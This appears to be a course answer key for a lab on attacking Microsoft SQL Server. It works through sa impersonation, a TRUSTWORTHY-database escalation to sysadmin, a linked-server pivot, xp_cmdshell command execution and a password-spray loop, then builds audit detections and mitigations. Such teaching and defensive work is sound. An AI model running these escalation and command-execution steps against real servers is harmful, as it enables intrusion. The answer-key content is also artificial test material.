# Answers: Microsoft SQL Attacks

Course: PEN-300, Module 15 — worked solutions

One validated path per exercise, not the only one. All work is benign and local: three containers you
own on a private Docker network, obviously-fake planted data, and a flag that is a lab string. Exact
output (build number, audit `action_id` values, file names) varies with your image/host — record what you
see. Commands run from the `m15-client` box (`docker compose exec client bash`); SQL is shown as entered
in `sqlcmd` (end batches with `GO`) or `mssqlclient.py`.

Starting foothold: `app_user:AppUserP@ss!` and `svc_reports:R3ports!Pass` on `sql-primary`, both
low-privilege.

## Exercise 1 — Discovery and authentication

```bash
nmap -Pn -p1433 --script ms-sql-info sql-primary        # version/edition (NTLM scripts are AD-only)
/opt/lab/scripts/connect.sh app_user                    # sqlcmd -S sql-primary -U app_user ... -C -N
```

```sql
SELECT @@VERSION;                                           -- SQL Server 2022 (RTM-CU13) ... on Linux
SELECT SYSTEM_USER AS me, IS_SRVROLEMEMBER('sysadmin') AS sa;   -- app_user, 0  (NOT sysadmin)
SELECT name, is_trustworthy_on, SUSER_SNAME(owner_sid) AS owner FROM sys.databases;
GO
-- SalesDB | 1 | sa      <- TRUSTWORTHY and owned by a sysadmin: an escalation primitive
SELECT name, product, data_source FROM sys.servers WHERE is_linked = 1;
GO
-- LINK_SECONDARY | | sql-secondary
```

**Answer.** Engine is SQL Server 2022 Developer on Linux. `app_user` is a plain login (server role
`public`, `IS_SRVROLEMEMBER('sysadmin')=0`). `SalesDB` is `TRUSTWORTHY ON` and owned by `sa` — flag it
now, it is Exercise 3's primitive. One linked server, `LINK_SECONDARY`, points at `sql-secondary`.
ATT&CK T1190 / T1046.

## Exercise 2 — Escalate via impersonation

```sql
-- connect.sh svc_reports
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');      -- svc_reports, 0
SELECT pe.name AS as_login
FROM sys.server_permissions p
JOIN sys.server_principals pe ON p.major_id = pe.principal_id
WHERE p.permission_name='IMPERSONATE'
  AND p.grantee_principal_id = SUSER_ID('svc_reports');
GO                                                      -- as_login: sa
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');      -- sa, 1   <- sysadmin
REVERT;
GO
```

**Answer.** The single grant `GRANT IMPERSONATE ON LOGIN::[sa] TO [svc_reports]` is the whole escalation.
`EXECUTE AS LOGIN='sa'` assumes sa's full server context until `REVERT`. ATT&CK T1134. Dead end worth
knowing: without that grant (or `IMPERSONATE ANY LOGIN`/sysadmin) `EXECUTE AS LOGIN` fails with a
permissions error — impersonation is not a universal primitive, it depends on the specific grant.

## Exercise 3 — Escalate via a trustworthy database

```sql
-- connect.sh app_user
SELECT IS_SRVROLEMEMBER('sysadmin');                   -- 0
USE SalesDB;
SELECT IS_MEMBER('db_owner');                          -- 1  (app_user is db_owner here)
GO
CREATE OR ALTER PROCEDURE dbo.usp_escalate WITH EXECUTE AS OWNER AS
BEGIN
    ALTER SERVER ROLE sysadmin ADD MEMBER [app_user];
END;
GO
EXEC dbo.usp_escalate;
GO
-- reconnect so the new role is in the login token:
-- connect.sh app_user
SELECT IS_SRVROLEMEMBER('sysadmin');                   -- 1   <- now sysadmin, no sa password used
GO
```

**Answer.** Three conditions together make this work: `SalesDB` is `TRUSTWORTHY ON`, it is owned by a
sysadmin (`sa`), and `app_user` is `db_owner`. `WITH EXECUTE AS OWNER` runs the proc as `dbo` → `sa`, and
`TRUSTWORTHY` lets that token act at **server** scope, so `ALTER SERVER ROLE sysadmin ADD MEMBER` is
permitted. Remove any one condition and it fails — that is the mitigation. ATT&CK T1098. Note: you may
need a fresh connection for `IS_SRVROLEMEMBER` to reflect the new membership (role is cached in the
session token).

## Exercise 4 — Traverse the linked server

```sql
-- as app_user (now sysadmin) or even before escalating: the link mapping is fixed to remote sa
SELECT * FROM OPENQUERY([LINK_SECONDARY],
       'SELECT SYSTEM_USER AS who, IS_SRVROLEMEMBER(''sysadmin'') AS sa');
GO   -- who = sa, sa = 1   : we land on sql-secondary AS SYSADMIN

-- read the flag out of the remote FinanceDB WITHOUT connecting to sql-secondary directly:
SELECT * FROM OPENQUERY([LINK_SECONDARY],
       'SELECT note FROM FinanceDB.dbo.payroll WHERE id = 1');
GO   -- FLAG{linked-server-pivot-NOTREAL}

-- execute a statement remotely (rpc out is enabled on the link):
EXEC ('SELECT name FROM sys.databases;') AT [LINK_SECONDARY];
GO
```

**Answer.** The link's login mapping (`sp_addlinkedsrvlogin ... @rmtuser=sa`) authenticates our remote
queries as `sa` on `sql-secondary`, so we inherit sysadmin there for free. `OPENQUERY` runs the
pass-through `SELECT` remotely; with `rpc out` true, `EXEC (...) AT` runs arbitrary statements. We
retrieved the flag without ever opening a session to `sql-secondary`. ATT&CK T1210. In the field this is
how you reach instances you cannot route to, and links can be chained.

## Exercise 5 — OS command execution with xp_cmdshell

```sql
-- local (sql-primary), as sysadmin:
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;          RECONFIGURE;
EXEC xp_cmdshell 'whoami';     -- mssql
EXEC xp_cmdshell 'id; uname -a';
GO
-- remote (sql-secondary) through the link:
EXEC ('EXEC sp_configure ''show advanced options'',1; RECONFIGURE;
       EXEC sp_configure ''xp_cmdshell'',1; RECONFIGURE;
       EXEC xp_cmdshell ''whoami'';') AT [LINK_SECONDARY];
GO
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;    -- clean up
GO
```

**Answer.** `whoami` returns **`mssql`**, not `NT AUTHORITY\SYSTEM`, because this is SQL Server on Linux:
`xp_cmdshell` spawns the command as the unprivileged `mssql` service account. That is a real foothold on
the host but not instant root — host privilege escalation is a separate (Module 09) problem. Quieter
alternatives: a **CLR assembly** with an `UNSAFE` shell method (no `sp_configure` toggle to log, but
needs `UNSAFE`/`TRUSTWORTHY`), OLE automation `sp_OACreate` (Windows only), or a SQL Agent `CmdExec` job
(Agent not enabled on the Linux image). ATT&CK T1059. Note the `sp_configure` toggle is always written to
the errorlog — inherently loud.

## Exercise 6 — Build the detections

```bash
# apply the audit config as sa (on sql-primary, and sql-secondary if you want the remote side):
sqlcmd -S sql-primary -U sa -P 'Str0ng!Primary#2022' -C -N -i /opt/lab/sql/detections.sql
# re-run a slice of the attacks (bad login, impersonation, role add, linked query, xp_cmdshell) ...
# then read it back:
sqlcmd -S sql-primary -U sa -P 'Str0ng!Primary#2022' -C -N -Q "
SELECT event_time, action_id, succeeded, server_principal_name,
       target_server_principal_name, object_name
FROM sys.fn_get_audit_file('/var/opt/mssql/audit/*.sqlaudit', DEFAULT, DEFAULT)
ORDER BY event_time DESC;"
```

Representative rows (action_id abbreviations vary by build):

```
FAILED_LOGIN                svc_reports / bad               -> T1110
LOGIN SUCCEEDED             app_user                        -> T1078
IMPERSONATE (SPIM)          svc_reports -> sa               -> T1134   (both principals named)
ADD MEMBER / ROLE CHANGE    app_user into sysadmin          -> T1098
SERVER OBJECT CHANGE        LINK_SECONDARY created/altered  -> T1210
EXECUTE xp_cmdshell         object_name = xp_cmdshell       -> T1059
```

```sql
EXEC xp_readerrorlog 0,1,N'xp_cmdshell';   -- "Configuration option 'xp_cmdshell' changed from 0 to 1"
EXEC xp_readerrorlog 0,1,N'Login failed';  -- failed auth, with the source
GO
```

**Answer / coverage.** Each technique maps to a named action group: impersonation →
`SERVER_PRINCIPAL_IMPERSONATION_GROUP` (uniquely names both the real and impersonated principal — the
cleanest MSSQL detection), the sysadmin add (from *either* escalation path) →
`SERVER_ROLE_MEMBER_CHANGE_GROUP`, the linked-server creation → `SERVER_OBJECT_CHANGE_GROUP`, the
`xp_cmdshell` run → the database audit spec's `EXECUTE` record. The `sp_configure` toggle is the one that
is *also* in the errorlog regardless of audit config. Tampering with the audit itself raises
`AUDIT_CHANGE_GROUP` (T1562.001), so a defender who ships audit files off-box sees even the cover-up.

## Exercise 7 — Credential-spray detection

```bash
for i in 1 2 3 4 5; do
  sqlcmd -S sql-primary -U sa -P "wrong$i" -C -N -Q "SELECT 1" 2>/dev/null || echo "failed try $i"
done
sqlcmd -S sql-primary -U sa -P 'Str0ng!Primary#2022' -C -N -Q "EXEC xp_readerrorlog 0,1,N'Login failed';"
```

**Answer.** Five failures for login `sa` from one client appear as five `FAILED_LOGIN` audit records and
five errorlog "Login failed for user 'sa'. Reason: Password did not match" lines, each with the client
address. The spray signature a SIEM rule alerts on: **N failed logins for one or many login names from a
single source within a short window**, especially targeting `sa`. ATT&CK T1110; in context it is usually
the opening of the chain (T1190).

## Exercise 8 — Build-then-detect matrix (capstone)

A representative completed matrix (full chain: `app_user` → trustworthy escalation → sysadmin → linked
pivot → flag + `xp_cmdshell`, with auditing on):

| Action | Artefact / server state | ATT&CK | SQL Server Audit group | Errorlog? |
|--------|-------------------------|--------|------------------------|-----------|
| failed logins (spray) | login failures, one source | T1110 | FAILED_LOGIN_GROUP | yes |
| auth as app_user | successful login | T1078 | SUCCESSFUL_LOGIN_GROUP | if login-audit=both |
| `EXECUTE AS LOGIN='sa'` | context switch, both principals | T1134 | SERVER_PRINCIPAL_IMPERSONATION_GROUP | no |
| trustworthy-DB → sysadmin | `app_user` added to sysadmin; proc created | T1098 | SERVER_ROLE_MEMBER_CHANGE_GROUP | no |
| linked-server query/exec | `sys.servers` row; remote sessions as sa | T1210 | SERVER_OBJECT_CHANGE_GROUP (create) | no |
| enable + run `xp_cmdshell` | config change; `mssql` child process | T1059 | DB spec EXECUTE on xp_cmdshell | **yes** (config) |

**Detection guidance (deliverable).** The smallest high-coverage control set: **(1) remove the three
standing misconfigurations** — the `IMPERSONATE ON LOGIN::sa` grant, `TRUSTWORTHY ON` on `SalesDB` (set
`TRUSTWORTHY OFF`, prefer module signing), and the fixed privileged linked-server login mapping (map to a
least-privilege remote account, disable `rpc out`) — which *prevents* techniques 2, 3 and 4 outright;
**(2) keep `xp_cmdshell` disabled** and alert on any `sp_configure` change via the errorlog; **(3) turn on
the server/database audit specifications and forward the audit files + errorlog off-box** so the rest is
*observed* and local tampering (`AUDIT_CHANGE_GROUP`) cannot erase it. Honest note on the quietest action:
the trustworthy-DB and impersonation escalations do **not** touch the errorlog and leave no OS artefact —
only the SQL audit groups catch them, which is the argument for having auditing on *before* an incident,
and for eliminating the misconfigurations so there is nothing to catch.

## Self-check quiz

1. What is the difference between a *login* and a *database user*, and which one carries `sysadmin`
   versus `db_owner`?
2. Exactly which permission lets `svc_reports` run `EXECUTE AS LOGIN='sa'`, and what undoes the context?
3. Name the three conditions that must all hold for the trustworthy-database escalation to work. Removing
   which one is the cleanest fix?
4. Why can a `db_owner` escalate to `sysadmin` in a `TRUSTWORTHY` database but not in a normal one?
5. What does a linked server's *login mapping* do, and why does it turn one compromised instance into a
   credentialed jump host?
6. What is the difference between `OPENQUERY` and `EXEC (...) AT`, and which server option must be enabled
   for the second?
7. On SQL Server on Linux, what OS identity does `xp_cmdshell` run as, and how does that differ from a
   typical Windows deployment?
8. Which single SQL Server Audit action group names *both* the real and the impersonated principal?
9. Which attack step in this module leaves a record in the **errorlog** regardless of whether SQL Server
   Audit is configured, and why?
10. You turned on SQL Server Audit only *after* the breach. Which two escalation actions would have left
    essentially no trace, and what does that tell you about when to enable auditing?

### Answers

1. A **login** is a server-level principal (in `sys.server_principals`) used to connect; a **database
   user** is a database-level principal (in `sys.database_principals`) a login maps into. `sysadmin` is a
   fixed **server** role (login layer); `db_owner` is a fixed **database** role (user layer).
2. `GRANT IMPERSONATE ON LOGIN::[sa] TO [svc_reports]`. `REVERT` pops the impersonated context off the
   execution stack and returns to the original login.
3. (a) the database is `TRUSTWORTHY ON`, (b) it is owned by a sysadmin (here `sa`), and (c) you are
   `db_owner` in it. Setting `TRUSTWORTHY OFF` is the cleanest, lowest-impact fix.
4. Because a normal database's `EXECUTE AS` token is sandboxed to the database — it is not honoured at
   server scope. `TRUSTWORTHY ON` removes that boundary, so a module running as the sysadmin-owned `dbo`
   carries a server-scoped token and can run server-level statements like `ALTER SERVER ROLE sysadmin`.
5. The login mapping tells the local instance "when principal X runs a remote query over this link,
   authenticate to the remote as Y." If Y is privileged (e.g. remote `sa`), anyone who can use the link
   inherits that remote privilege with no remote credentials — the instance becomes a credentialed pivot.
6. `OPENQUERY` runs a pass-through **query** (typically `SELECT`) on the remote and returns a rowset;
   `EXEC (...) AT` runs an arbitrary **statement/procedure** remotely. `EXEC ... AT` requires the link's
   **`rpc out`** server option to be `true`.
7. It runs as the unprivileged **`mssql`** service account. On Windows it typically runs as the SQL
   Server service account, which is often a domain account or even `LocalSystem` — a far more powerful
   context.
8. `SERVER_PRINCIPAL_IMPERSONATION_GROUP`.
9. Enabling `xp_cmdshell` via `sp_configure` — the engine always writes "Configuration option
   'xp_cmdshell' changed from 0 to 1" to the errorlog. (Failed logins also appear in the errorlog when
   login auditing includes failures, which is the default.)
10. The **impersonation** (`EXECUTE AS LOGIN='sa'`) and the **trustworthy-DB → sysadmin** escalation leave
    no errorlog line and no OS artefact — only the SQL audit groups record them. The lesson: auditing must
    be enabled *before* an incident, and eliminating the underlying misconfigurations is better still,
    since there is then nothing to detect.
